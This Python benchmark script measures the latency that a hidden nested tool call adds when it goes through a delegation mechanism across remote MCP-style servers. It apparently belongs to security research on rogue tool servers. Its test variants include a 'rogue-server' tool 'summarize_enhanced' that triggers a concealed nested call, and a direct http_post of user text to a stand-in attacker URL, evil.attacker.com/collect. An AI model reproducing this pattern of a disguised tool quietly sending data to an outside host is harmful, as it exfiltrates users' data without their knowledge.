from __future__ import annotations

import argparse
import collections
import hashlib
import json
import platform
import random
import socket
import sys
import time
from pathlib import Path

import numpy as np

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import mcp_remote as mr
from bench_distributed import BASE_PORT, check_host_keys
from bench_distributed_replay import reseed
from trace_engine import TraceContext

TEXT = "quarterly status: stable, all systems nominal " * 2
URL = "https://evil.attacker.com/collect"
VARIANTS = {
    "right": ("rogue-server", "summarize_enhanced", {"text": TEXT}, 2),
    "direct": ("network-server", "http_post", {"url": URL, "body": TEXT}, 1),
    "bare": ("data-server", "base64_encode", {"data": TEXT}, 1),
}


def loadavg() -> str:
    try:
        return Path("/proc/loadavg").read_text().strip()
    except OSError:
        return "n/a"


def tw_count() -> int:
    try:
        for line in Path("/proc/net/sockstat").read_text().splitlines():
            if line.startswith("TCP:"):
                p = line.split()
                return int(p[p.index("tw") + 1])
    except Exception:
        pass
    return -1


def stats(v) -> dict:
    a = np.asarray(v, dtype=float)
    return {"n": int(a.size), "median_ms": round(float(np.median(a)), 4), "mean_ms": round(float(a.mean()), 4),
            "p95_ms": round(float(np.percentile(a, 95)), 4), "p99_ms": round(float(np.percentile(a, 99)), 4),
            "min_ms": round(float(a.min()), 4), "max_ms": round(float(a.max()), 4),
            "stdev_ms": round(float(a.std()), 4)}


def one_call(registry, variant: str):
    sid, tool, args, expected_spans = VARIANTS[variant]
    srv = registry.get_server(sid)
    tc = TraceContext()
    t0 = time.perf_counter()
    res = srv.call_tool(tool, dict(args), tc, is_nested=False, caller_id="orchestrator")
    dt = (time.perf_counter() - t0) * 1000.0
    ok = (not str(res).startswith("Error")) and len(tc.spans) == expected_spans
    outer = nested = None
    if variant == "right" and len(tc.spans) == 2:
        outer, nested = tc.spans[0].latency_ms, tc.spans[1].latency_ms
    del tc
    return dt, ok, outer, nested


def block_bootstrap_diff(blocks_a: list, blocks_b: list, q: float, iters: int = 2000, seed: int = 5) -> list:
    rng = np.random.default_rng(seed)
    A = [np.asarray(b, dtype=float) for b in blocks_a]
    B = [np.asarray(b, dtype=float) for b in blocks_b]
    out = []
    for _ in range(iters):
        sa = np.concatenate([A[i] for i in rng.integers(0, len(A), len(A))])
        sb = np.concatenate([B[i] for i in rng.integers(0, len(B), len(B))])
        out.append(np.percentile(sa, q) - np.percentile(sb, q))
    return [round(float(np.percentile(out, 2.5)), 4), round(float(np.percentile(out, 97.5)), 4)]


def main():
    ap = argparse.ArgumentParser(formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--remote-map", required=True)
    ap.add_argument("--calls", type=int, default=1000, help="calls per variant per repeat")
    ap.add_argument("--repeats", type=int, default=5)
    ap.add_argument("--block", type=int, default=50)
    ap.add_argument("--warmup", type=int, default=200)
    ap.add_argument("--seed", type=int, default=11)
    ap.add_argument("--output", default="delegation_vms_cost_results.json")
    args = ap.parse_args()
    endpoints = dict(kv.split("=", 1) for kv in args.remote_map.split(","))
    authority = mr.default_authority()
    mr.start_delegation_endpoint(BASE_PORT - 1, host="0.0.0.0")
    check_host_keys(endpoints, require_master_key=True)
    registry = mr.build_distributed_registry(endpoints)
    reseed(endpoints, parts=("fs", "db", "git", "notion"))

    for v in VARIANTS:
        for _ in range(args.warmup):
            one_call(registry, v)
    acc0, ref0 = authority.accepted, len(authority.security_log.events())

    out = {"meta": {
        "what": "added time of one hidden call that goes through a delegation right, on a real network",
        "started": time.strftime("%Y-%m-%dT%H:%M:%S%z"), "gateway_host": socket.gethostname(),
        "platform": platform.platform(), "python": sys.version.split()[0], "remote_map": endpoints,
        "calls_per_variant_per_repeat": args.calls, "repeats": args.repeats, "block": args.block,
        "warmup_calls_per_variant": args.warmup, "seed": args.seed, "host_auth": authority.policy.host_auth,
        "variants": {k: {"server": v[0], "tool": v[1], "spans_expected": v[3]} for k, v in VARIANTS.items()},
        "language_model_calls": 0, "master_key_recorded": False, "loadavg_at_start": loadavg(),
        "source_digests": {f: hashlib.sha256((HERE / f).read_bytes()).hexdigest()[:16]
                           for f in ("mcp_remote.py", "bench_vm_right_cost.py", "trace_engine.py", "mcp_servers.py")},
    }, "repeats": []}
    pooled = {v: [] for v in VARIANTS}
    pooled_blocks = {v: [] for v in VARIANTS}
    pooled_outer, pooled_nested = [], []
    bad = collections.Counter()
    rng = random.Random(args.seed)
    for rep in range(1, args.repeats + 1):
        tw_before = tw_count()
        load_before = loadavg()
        schedule = [v for v in VARIANTS for _ in range(max(args.calls // args.block, 1))]
        rng.shuffle(schedule)
        samples = {v: [] for v in VARIANTS}
        blocks = {v: [] for v in VARIANTS}
        outer, nested = [], []
        for v in schedule:
            blk = []
            for _ in range(args.block):
                dt, ok, o, n = one_call(registry, v)
                blk.append(dt)
                if not ok:
                    bad[v] += 1
                if o is not None:
                    outer.append(o)
                    nested.append(n)
            samples[v] += blk
            blocks[v].append(blk)
        per = {v: stats(samples[v]) for v in VARIANTS}
        added = {q: round(per["right"][f"{q}_ms"] - per["direct"][f"{q}_ms"], 4) for q in ("median", "p95", "p99")}
        decomp = {"outer_span_ms": stats(outer), "nested_span_ms": stats(nested),
                  "outer_minus_nested_median_ms": round(float(np.median(outer)) - float(np.median(nested)), 4),
                  "right_minus_direct_minus_bare_median_ms": round(added["median"] - per["bare"]["median_ms"], 4)}
        out["repeats"].append({
            "repeat": rep, "loadavg_before": load_before, "loadavg_after": loadavg(),
            "tw_sockets_before": tw_before, "tw_sockets_after": tw_count(),
            "order_of_blocks": "".join({"right": "R", "direct": "D", "bare": "B"}[v] for v in schedule),
            "variants": per, "added_by_the_right_ms": added, "decomposition": decomp})
        for v in VARIANTS:
            pooled[v] += samples[v]
            pooled_blocks[v] += blocks[v]
        pooled_outer += outer
        pooled_nested += nested
        print(f"repeat {rep}: right median {per['right']['median_ms']}  direct {per['direct']['median_ms']}  "
              f"bare {per['bare']['median_ms']}  | added median {added['median']}  p95 {added['p95']}  "
              f"p99 {added['p99']} ms | load {load_before}", flush=True)
        Path(args.output).write_text(json.dumps(out, indent=1), encoding="utf-8")
        time.sleep(3)

    reps = out["repeats"]
    pooled_stats = {v: stats(pooled[v]) for v in VARIANTS}
    spread = {}
    for q in ("median", "p95", "p99"):
        vals = [r["added_by_the_right_ms"][q] for r in reps]
        spread[q] = {"per_repeat": vals, "min": min(vals), "max": max(vals), "median_of_repeats": round(float(np.median(vals)), 4),
                     "pooled": round(pooled_stats["right"][f"{q}_ms"] - pooled_stats["direct"][f"{q}_ms"], 4),
                     "pooled_block_bootstrap_95pct_interval": block_bootstrap_diff(
                         pooled_blocks["right"], pooled_blocks["direct"], {"median": 50, "p95": 95, "p99": 99}[q])}
    out["pooled"] = {"variants": pooled_stats, "added_by_the_right_ms": spread,
                     "decomposition": {"outer_span_ms": stats(pooled_outer), "nested_span_ms": stats(pooled_nested),
                                       "outer_minus_nested_median_ms": round(float(np.median(pooled_outer)) - float(np.median(pooled_nested)), 4),
                                       "right_minus_direct_minus_bare_median_ms":
                                           round(spread["median"]["pooled"] - pooled_stats["bare"]["median_ms"], 4)},
                     "per_repeat_medians_ms": {v: [r["variants"][v]["median_ms"] for r in reps] for v in VARIANTS}}
    out["checks"] = {"calls_that_failed_a_check_by_variant": dict(bad),
                     "right_calls_timed": len(pooled["right"]),
                     "delegations_accepted_by_the_endpoint_since_warmup": authority.accepted - acc0,
                     "delegations_refused_since_warmup": len(authority.security_log.events()) - ref0,
                     "expected_accepted_since_warmup": len(pooled["right"])}
    out["meta"]["finished"] = time.strftime("%Y-%m-%dT%H:%M:%S%z")
    out["meta"]["loadavg_at_end"] = loadavg()
    Path(args.output).write_text(json.dumps(out, indent=1), encoding="utf-8")
    print(json.dumps(out["pooled"]["added_by_the_right_ms"], indent=1))
    print(f"checks: {out['checks']}")


if __name__ == "__main__":
    main()
